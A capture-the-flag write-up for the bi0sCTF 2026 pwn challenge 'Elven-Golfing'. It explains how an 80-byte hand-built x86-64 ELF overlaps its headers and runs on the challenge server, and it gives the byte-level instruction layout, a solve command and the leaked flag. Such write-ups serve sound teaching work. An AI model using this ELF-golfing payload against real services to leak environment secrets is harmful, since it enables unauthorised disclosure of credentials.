# Elven-Golfing

**Event:** bi0sCTF 2026
**Category:** Pwn
**Flag:** `bi0sctf{t2E3bNMIXAwaVO5UiR31bQ==}`

---

> *"Let's go golfing!"*

Send a **hex-encoded x86-64 ELF of at most 80 bytes** to the service. The server decodes it,
checks it looks like an x86-64 ELF, and runs it as user `ctf`. Make it leak the flag.

---

## 1. The service

```
socat TCP-LISTEN:1337,reuseaddr,fork EXEC:/home/ctf/runner,su=ctf,pipes
```

`runner` (root-owned, runs as `ctf` via socat's `su=ctf`):

1. `read()` hex from stdin; `hex_decode()` into a buffer whose **output is hard-capped at `0x50` = 80 bytes**.
2. `mkstemp("/tmp/rs_XXXXXX")`, `fchmod(0755)`, write the bytes, close.
3. Gate: `system("readelf -h <tmp> | grep -q 'Advanced Micro Devices X86-64'")`.
4. `socket(AF_UNIX)` + `connect()` to an abstract-named root `readfile` daemon.
5. `fork()`; child sets `fd0=/dev/null`, `fd1/2=` the player socket, `fd3=` the daemon socket,
   then `execl(tmpfile, tmpfile, NULL)`.

So our 80-byte ELF runs as `ctf`, talks to the player on **fd1**, and there is **no seccomp**.

The shipped `/flag` is `root:root 0400` (unreadable by `ctf`). With 54 solves the deployed flag
obviously differed — the whole puzzle is *how do you read it in 80 bytes?*

---

## 2. Fitting an executable ELF into 80 bytes (the overlay trick)

A normal ELF header (64 B) + one program header (56 B) is already 120 B. The classic golf is to
**overlap the program header onto the ELF header** and let header fields double as code.

Key facts (all verified):

- The kernel's `binfmt_elf` only checks `e_ident[0:4]==ELFMAG`, `e_type`, `elf_check_arch()`
  (`e_machine==62`) and `e_phentsize`. It **does not validate `EI_CLASS`/`EI_DATA`/`EI_VERSION`**,
  so those bytes are free.
- `readelf` prints *"Advanced Micro Devices X86-64"* purely from `e_machine==62`, regardless of the
  ident bytes — the gate passes.
- Set `e_phoff = 24` so the 56-byte phdr aliases the header from offset 24. Working the arithmetic
  back, **execution begins at file offset 1**: bytes `45 4c 46` ("ELF") decode as three harmless
  REX prefixes, and **offset 4 (`EI_CLASS`) is the first real opcode** — a free branch.
  - `EI_CLASS = 0xE8` → `call rel32` ("call-trick"): the call **pushes offset 9** as a return
    address, giving us a free pointer to the ident-pad bytes.
- `p_flags = 5` (R|X, no W) makes the mapping read-only, which causes the loader's `padzero()`
  (BSS-zeroing) to silently fail — so **all 80 file bytes stay intact and executable**. The only
  writable memory is the **stack**.

Free byte budget after all the forced fields: roughly `off20-23`, `off48-53`, `off64-67`,
`off72-79`, bridged by two "clean sled" regions (`off54-63`, `off68-71`) that act as free
pass-throughs **only while `rax` holds a writable (stack) pointer**.

---

## 3. Why you can't just read a file

- **Direct `open()`.** Swept every plausible ≤6-char path (`/flag`, relative `flag`→`/home/ctf/flag`,
  `/flg`, …) with `open(path,0)` + `sendfile(1,fd,NULL,big)`. All empty → no ctf-readable flag file.
  Longer paths don't fit (loading the address needs `lea` = 7 B, which blows the budget).

- **The root `readfile` daemon on fd3.** It auto-reads the sender's credentials (`SO_PASSCRED`) and
  refuses with `error: uid mismatch (you=%d, owner=%d)` unless the file's owner == sender uid. As
  `ctf` we can never make it serve root's `/flag`.

- **A daemon relay** (`write(3, path)` then `sendfile(1, 3, NULL, n)`) needs ~22–25 instruction
  bytes. But both sled regions require `rax` = writable, and **every `syscall` clobbers `rax` to the
  return value**, so each sled following a syscall faults — forcing you to `jmp` over them (2 B
  each). That leaves only ~16 usable bytes. **The relay does not fit 80 bytes.**

Dead end on reading a file. So — *golfing* — the flag must be somewhere a single syscall can reach.

---

## 4. The solve: dump the environment

The flag is in the **environment**. `runner`'s `execl()` forwards its `environ`, and socat's
`su=ctf,pipes` passes the env through to the child (the `SOCAT_*` vars in the dump prove it). A
golfing-sized leak is just:

```
write(1, envp[0], n)
```

At process entry the stack is `[argc][argv...][NULL][envp...]`. Because the call-trick pushed a
return address, `rsp` is `original-8`, so with `argc==1` the first env pointer sits at **`[rsp+0x20]`**.
`envp[0]` points directly at the first env string, and the env strings are contiguous — so one
`write` of `n` bytes from there dumps the whole environment to the player on fd1.

### The gotcha: count overshoot → `EFAULT`

`write(1, envp[0], 0x1000)` returns **`-1 EFAULT` with 0 bytes** — the strings sit just below the
top of the stack, so a large count runs off the end of the mapping and the write fails *wholesale*
(no partial write to a pipe here). Fix: **sweep the count high→low**; the first non-faulting value
(here `n=0x200`) captures the full environment.

### Instruction layout (keeping `rax` = stack ptr across the sleds)

```
off4 :  E8 0B 00 00 00         call off20            ; (pushes &off9, ignored)
off20:  54 58                  push rsp ; pop rax     ; rax = rsp  (sled-safe)
        EB 18                  jmp off48
off48:  48 8B 74 24 20         mov rsi, [rsp+0x20]    ; rsi = envp[0]
        50                     push rax               ; filler (rax untouched)
  off54-63 sled                                       ; rax valid → glide
off64:  66 BA 00 02            mov dx, 0x200          ; rdx = count (swept)
  off68-71 sled                                       ; rax valid → glide
off72:  6A 01 5F               push 1 ; pop rdi       ; rdi = 1 (player)
        6A 01 58               push 1 ; pop rax       ; rax = 1 (write)
        0F 05                  syscall                ; write(1, envp[0], rdx)
```

Everything else (`e_type`, `e_machine`, `p_vaddr`, the sleds, etc.) is forced header/phdr data that
either decodes to harmless `[rax]`-ops or is jumped over.

---

## 5. Firing it

```bash
python3 -I solve_env.py 3.111.13.29 <PORT>
```

Output:

```
n=0x200 bodylen=512 <<<< FLAG
   >>> bi0sctf{t2E3bNMIXAwaVO5UiR31bQ==}
=== env vars captured ===
   FLAG=bi0sctf{t2E3bNMIXAwaVO5UiR31bQ==}
   HOME=/home/ctf
   PWD=/home/ctf
   SOCAT_PEERADDR=...
   USER=ctf
   container=podman
```


---

## 6. Takeaways

- A "64-bit" ELF whose `EI_CLASS` byte is arbitrary still executes — the kernel never checks it, and
  that byte becomes your first opcode.
- When reading a file is impossible in the byte budget, remember the process **environment** is
  right there on the stack and reachable in one syscall.
- `write()` with a count running past a mapping boundary can fail *entirely* (`EFAULT`, 0 bytes)
  rather than partially — sweep the length.
